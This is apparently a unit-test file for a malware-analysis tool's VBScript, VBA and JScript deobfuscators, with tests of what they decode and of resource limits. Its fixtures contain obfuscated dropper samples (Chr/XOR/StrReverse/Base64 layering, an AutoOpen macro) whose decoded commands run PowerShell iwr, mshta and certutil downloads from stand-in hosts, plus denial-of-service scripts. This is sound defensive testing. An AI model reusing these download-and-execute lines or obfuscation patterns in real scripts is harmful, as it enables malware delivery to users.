'use strict';
// script-eval.test.js — the VBScript / VBA and JScript evaluators
// (src/decoders/vbs-obfuscation.js, jscript-obfuscation.js,
// script-eval.js): what they resolve, what they leave alone, when they
// make a finding, and that hostile scripts stay within their bounds.

const test = require('node:test');
const assert = require('node:assert/strict');

const D = require('../../scripts/misc/deobf_depth.js');
const { scriptEncode } = require('../deobf-depth/transforms.js');

const L = D.loadLoupe({});
const Det = L.EncodedContentDetector;

function vbs(text, tag) {
  const d = new Det();
  const c = d._findVbsObfuscationCandidates(text, { formatTag: tag || 'vbs' });
  return { d, c, top: c[0] };
}
function js(text, tag) {
  const d = new Det();
  const c = d._findJScriptObfuscationCandidates(text, { formatTag: tag || 'js' });
  return { d, c, top: c[0] };
}
async function scan(text, formatTag) {
  const d = new Det();
  return d.scan(text, new TextEncoder().encode(text), { fileType: '', formatTag });
}
const evalFindings = (list) => (list || []).filter(f => f && /^(?:VBScript|JScript) deobfuscation$/.test(f.encoding));
const layerTexts = (list) => {
  const out = [];
  const walk = (fs) => { for (const f of fs || []) { if (f._deobfuscatedText) out.push(f._deobfuscatedText); walk(f.innerFindings); } };
  walk(list);
  return out;
};

// ── VBScript: what resolves ────────────────────────────────────────────────

test('VBScript: Chr with arithmetic, ChrW(&H..), StrReverse, Replace, Mid, Split / Join fold to literals', () => {
  const src = [
    'a = Chr(104) & Chr(116 + 0) & ChrW(&H74) & Chr(224 / 2) & Chr(115 Xor 0)',
    'b = StrReverse("dilavni.elpmaxe.ld")',
    'c = Replace("/s~t~age.p~s1", "~", "")',
    'd = Mid("xxWScript.Shellyy", 3, 13) & Left("!", 0) & Right("abc", 0)',
    'e = Join(Split("po|wer|shell", "|"), "")',
    'Set o = CreateObject(d)',
    'o.Run e & " -c iwr " & a & "://" & b & c, 0',
  ].join('\n');
  const { top } = vbs(src);
  assert.ok(top, 'a candidate');
  const t = top.deobfuscated;
  assert.match(t, /^a = "https"$/m);
  assert.match(t, /^b = "dl\.example\.invalid"$/m);
  assert.match(t, /^c = "\/stage\.ps1"$/m);
  assert.match(t, /^d = "WScript\.Shell"$/m);
  assert.match(t, /^e = "powershell"$/m);
  assert.match(t, /o\.Run "powershell -c iwr https:\/\/dl\.example\.invalid\/stage\.ps1", 0/);
});

test('VBScript: a decoder function with an XOR key, called from another module (VBA)', () => {
  const key = 23;
  const hex = Array.from('https://m.example.invalid/x.ps1').map(c => ((c.charCodeAt(0) ^ key) & 255).toString(16).padStart(2, '0').toUpperCase()).join('');
  const src = [
    'Attribute VB_Name = "Module1"',
    'Sub AutoOpen()',
    '    Dim u',
    '    u = Dk("' + hex + '")',
    '    Shell "powershell -c iwr " & u, vbHide',
    'End Sub',
    'Attribute VB_Name = "Module2"',
    'Public Function Dk(ByVal s As String) As String',
    '    Dim i As Long',
    '    For i = 1 To Len(s) Step 2',
    '        Dk = Dk & Chr$(Val("&H" & Mid$(s, i, 2)) Xor ' + key + ')',
    '    Next i',
    'End Function',
  ].join('\n');
  const { top } = vbs(src, 'vba');
  assert.match(top.deobfuscated, /u = "https:\/\/m\.example\.invalid\/x\.ps1"/);
  // The decoder function keeps its text: its lines ran with many values.
  assert.match(top.deobfuscated, /Dk = Dk & Chr\$\(Val\("&H" & Mid\$\(s, i, 2\)\) Xor 23\)/);
});

test('VBScript: Execute onion, three layers, each a layer of the finding', async () => {
  const payload = 'CreateObject("WScript.Shell").Run "mshta http://198.51.100.5/x.hta", 0';
  const l2 = 'Execute StrReverse("' + payload.split('').reverse().join('').replace(/"/g, '""') + '")';
  const l1 = 'ExecuteGlobal ' + Array.from(l2).map(c => 'Chr(' + c.charCodeAt(0) + ')').join(' & ');
  const src = 'Dim a\na = Array(' + Array.from(l1).map(c => c.charCodeAt(0) + 3).join(', ') + ')\nFor Each c In a\n    s = s & Chr(c - 3)\nNext\nExecute s\n';
  const f = evalFindings(await scan(src, 'vbs'));
  assert.equal(f.length, 1);
  assert.ok(['high', 'critical'].includes(f[0].severity));
  const texts = layerTexts(f);
  assert.ok(texts.some(t => t.trim() === payload), 'the innermost layer is the payload');
  // The top text has every layer in place.
  assert.ok(f[0]._deobfuscatedText.includes(payload));
  assert.equal(f[0].innerFindings[0].innerFindings[0].innerFindings[0]._deobfuscatedText.trim(), payload);
  assert.ok(f[0].iocs.some(i => i.url === 'http://198.51.100.5/x.hta'));
});

test('VBScript: MSXML bin.base64 and ADODB.Stream turn Base64 into text', () => {
  const b64 = Buffer.from('powershell -nop -c iwr https://b.example.invalid/p').toString('base64');
  const src = [
    'Function D(s)',
    '    Set x = CreateObject("Msxml2.DOMDocument.6.0").createElement("b")',
    '    x.DataType = "bin.base64"',
    '    x.Text = s',
    '    Set st = CreateObject("ADODB.Stream")',
    '    st.Type = 1',
    '    st.Open',
    '    st.Write x.nodeTypedValue',
    '    st.Position = 0',
    '    st.Type = 2',
    '    st.Charset = "us-ascii"',
    '    D = st.ReadText',
    'End Function',
    'CreateObject("WScript.Shell").Run D("' + b64 + '"), 0',
  ].join('\n');
  const { top } = vbs(src);
  assert.match(top.deobfuscated, /\.Run "powershell -nop -c iwr https:\/\/b\.example\.invalid\/p", 0/);
});

test('VBScript: what cannot be known stays as the script wrote it', () => {
  const src = 'p = Environ("TEMP") & StrReverse("exe.a\\")\nSet s = CreateObject(StrReverse("llehS.tpircSW"))\ns.Run p, 0';
  const { top } = vbs(src);
  assert.match(top.deobfuscated, /^p = Environ\("TEMP"\) & "\\a\.exe"$/m);
  assert.match(top.deobfuscated, /CreateObject\("WScript\.Shell"\)/);
  assert.ok(!/⟨/.test(top.deobfuscated));
});

test('VBScript: script blocks of an HTA share one scope', () => {
  const html = '<html><head><HTA:APPLICATION ID="x"/>\n<script language="VBScript">\nk = StrReverse("exe.dmc")\n</script>\n<script language="vbscript">\nCreateObject("WScript.Shell").Run k & " /c whoami", 0\n</script></head></html>';
  const { c } = vbs(html, 'hta');
  assert.equal(c.length, 2);
  assert.match(c[1].deobfuscated, /Run "cmd\.exe \/c whoami", 0/);
  assert.equal(html.slice(c[1].offset, c[1].offset + c[1].length), c[1].raw);
});

// ── VBScript: what is not reported ─────────────────────────────────────────

test('VBScript: ordinary string building is not a finding', async () => {
  const benign = [
    'Option Explicit',
    'Const HOST = "intranet.example.com"',
    'Dim msg, url, q',
    'q = Chr(34)',
    'url = "https://" & HOST & "/api/upload"',
    'msg = "Copied " & q & WScript.Arguments(0) & q & vbCrLf & "Done."',
    'MsgBox msg & vbTab & Replace(url, "/", "\\")',
    'Set sh = CreateObject("WScript.Shell")',
    'sh.Run "cmd.exe /c copy " & q & WScript.Arguments(0) & q & " C:\\Backup\\", 0, True',
  ].join('\n');
  assert.equal(evalFindings(await scan(benign, 'vbs')).length, 0);
  // Event handlers generated with ExecuteGlobal (game and installer
  // scripts do this): the code says nothing the source does not.
  const generated = 'For i = 1 To 3\n    ExecuteGlobal "Sub Kicker" & i & "_Hit : PlaySound ""fx_kicker"" : End Sub"\nNext\n';
  assert.equal(evalFindings(await scan(generated, 'vbs')).length, 0);
});

// ── JScript ────────────────────────────────────────────────────────────────

test('JScript: fromCharCode with a key, split/reverse/join, replace, escapes and an eval layer', async () => {
  const cmd = 'powershell -nop -c iwr https://j.example.invalid/p.ps1';
  const layer = 'new ActiveXObject(["WScr", "ipt.", "Shell"].join("")).Run(d([' + Array.from(cmd).map(c => c.charCodeAt(0) + 9).join(',') + ']), 0);';
  const src = 'function d(a) { var s = ""; for (var i = 0; i < a.length; i++) s += String.fromCharCode(a[i] - 9); return s; }\n'
    + 'var u = "\\x68\\x74\\x74\\x70";\n'
    + 'var l = ' + JSON.stringify(layer.split('').reverse().join('')) + ';\n'
    + 'eval(l.split("").reverse().join(""));\n'
    + 'var t = "ht~tp~s:".replace(/~/g, "");\n';
  const f = evalFindings(await scan(src, 'js'));
  assert.equal(f.length, 1);
  const top = f[0]._deobfuscatedText;
  assert.match(top, /var u = 'http';/);
  assert.match(top, /var t = 'https:';/);
  assert.match(top, /new ActiveXObject\('WScript\.Shell'\)\.Run\('powershell -nop -c iwr https:\/\/j\.example\.invalid\/p\.ps1', 0\)/);
  assert.ok(f[0].iocs.some(i => i.url === 'https://j.example.invalid/p.ps1'));
  assert.equal(f[0].innerFindings[0].encoding, 'JScript eval');
});

test('JScript: Function(...)() and a string table read through a rotated decoder', () => {
  const src = "var _0x1a = ['https://r.example.invalid/c', 'href', 'location'];\n"
    + "(function (a, n) { while (--n) a.push(a.shift()); }(_0x1a, 4));\n"
    + "function _0x2b(i) { return _0x1a[i]; }\n"
    + "window[_0x2b(2)][_0x2b(1)] = _0x2b(0);\n"
    + "new Function(String.fromCharCode(97,108,101,114,116,40,49,41))();\n";
  const { top } = js(src);
  // `while (--n)` from 4 turns the three entries three times: back where
  // they were.
  assert.match(top.deobfuscated, /window\.location\.href = 'https:\/\/r\.example\.invalid\/c';/);
  assert.equal(top.layers[0].kind, 'Function');
  assert.equal(top.layers[0].code, 'alert(1)');
});

test('JScript: ordinary code is not a finding', async () => {
  const benign = 'var parts = ["a", "b"]; var s = parts.join("-");\n'
    + 'function pad(n) { return ("00" + n).slice(-2); }\n'
    + 'document.title = "Report " + pad(3) + " of " + pad(12);\n'
    + 'var hasXhr = typeof window.ActiveXObject !== "undefined";\n';
  assert.equal(evalFindings(await scan(benign, 'js')).length, 0);
});

// ── Script Encoder (.vbe / .jse) ───────────────────────────────────────────

test('Script Encoder: a .vbe decodes, and its VBScript is evaluated', async () => {
  const plain = 'Set o = CreateObject(StrReverse("llehS.tpircSW"))\r\no.Run "certutil -urlcache -f http://e.example.invalid/a a.exe <x> @", 0';
  const enc = scriptEncode(plain);
  const d = new Det();
  const c = d._findScriptEncodedCandidates('<script language="VBScript.Encode">' + enc + '</script>', {});
  assert.equal(c.length, 1);
  assert.equal(new TextDecoder().decode(d._decodeScriptEncoded(c[0].raw)), plain);
  const list = await scan(enc, 'plaintext');
  const texts = layerTexts(list);
  assert.ok(texts.some(t => t.includes('CreateObject("WScript.Shell")')), 'the decoded script is deobfuscated');
});

// ── Hostile scripts ────────────────────────────────────────────────────────
// Each stays inside the per-file budget (PARSER_LIMITS.SCRIPT_EVAL_*): it
// finishes, quickly, without a huge string or a deep stack.

const LIMIT_MS = 4000; // the evaluation budget (2 s) and the rewrite's (0.5 s), with room for a slow box

function timed(fn) {
  const t0 = Date.now();
  const r = fn();
  return { r, ms: Date.now() - t0 };
}

const HOSTILE_VBS = {
  'String() of a hundred million': 'x = String(100000000, "A")\nExecute x',
  'a loop that doubles a string': 's = "AB"\nFor i = 1 To 200\n    s = s & s\nNext\nExecute s',
  'Space() and Replace() amplification': 's = Space(1000000)\nFor i = 1 To 50\n    s = Replace(s, " ", "  ")\nNext',
  'an endless Do loop': 'Do\n    n = Chr(65)\nLoop',
  'a script that Executes itself': 'c = "Execute c"\nExecute c',
  'unbounded recursion': 'Function F(x)\n    F = F(x & "a")\nEnd Function\ny = F("")',
  'ten thousand nested parentheses': 'x = ' + '('.repeat(10000) + '1' + ')'.repeat(10000),
  'a hundred thousand Chr() in one expression': 'x = ' + Array(100000).fill('Chr(65)').join(' & '),
  'a megabyte of one keyword': 'Execute '.repeat(130000),
  'a deep member chain': 'x = a' + '.b'.repeat(50000),
};

for (const [name, src] of Object.entries(HOSTILE_VBS)) {
  test('hostile VBScript: ' + name, () => {
    const { r, ms } = timed(() => vbs(src));
    assert.ok(ms < LIMIT_MS, name + ' took ' + ms + ' ms');
    for (const c of r.c) assert.ok(c.deobfuscated.length <= Math.max(2 * 1024 * 1024, 4 * src.length), 'output bounded');
  });
}

const HOSTILE_JS = {
  'an endless loop': 'while (true) { n = String.fromCharCode(65); }',
  'a loop that doubles a string': 'var s = "ab"; for (var i = 0; i < 200; i++) s += s; eval(s);',
  'repeat() of a billion': 'var s = "a".repeat(1e9); eval(s);',
  'an array of a billion': 'var a = new Array(1e9); a[1e9 - 1] = 1; a.join(",");',
  'catastrophic regular expression': 'var s = "' + 'a'.repeat(40) + '!"; s.replace(/(a+)+$/, ""); s.split(/(a|a)*b/);',
  'unbounded recursion': 'function f(x) { return f(x + "a"); } f("");',
  'an eval that evals itself': 'var c = "eval(c)"; eval(c);',
  'ten thousand nested parentheses': 'var x = ' + '('.repeat(10000) + '1' + ')'.repeat(10000) + ';',
  'a hundred thousand concatenations': 'var x = ' + Array(100000).fill('"a"').join(' + ') + ';',
  'a megabyte of one keyword': 'eval('.repeat(170000),
  'a deep member chain': 'var x = a' + '.b'.repeat(50000) + ';',
  'fromCharCode of a million arguments': 'var s = String.fromCharCode(' + Array(200000).fill('65').join(',') + '); eval(s);',
};

for (const [name, src] of Object.entries(HOSTILE_JS)) {
  test('hostile JScript: ' + name, () => {
    const { r, ms } = timed(() => js(src));
    assert.ok(ms < LIMIT_MS, name + ' took ' + ms + ' ms');
    for (const c of r.c) assert.ok(c.deobfuscated.length <= Math.max(2 * 1024 * 1024, 4 * src.length), 'output bounded');
  });
}

test('the budget is per file: one scan shares it across both evaluators and every layer', async () => {
  const d = new Det();
  const src = 'Do\n    s = Chr(65)\nLoop\n';
  const t0 = Date.now();
  await d.scan(src, new TextEncoder().encode(src), { fileType: '', formatTag: 'vbs' });
  assert.ok(Date.now() - t0 < LIMIT_MS);
  const b = d._finderBudget && d._finderBudget.scriptEval;
  assert.ok(b && b.spent, 'the endless loop spent the file\'s budget');
});
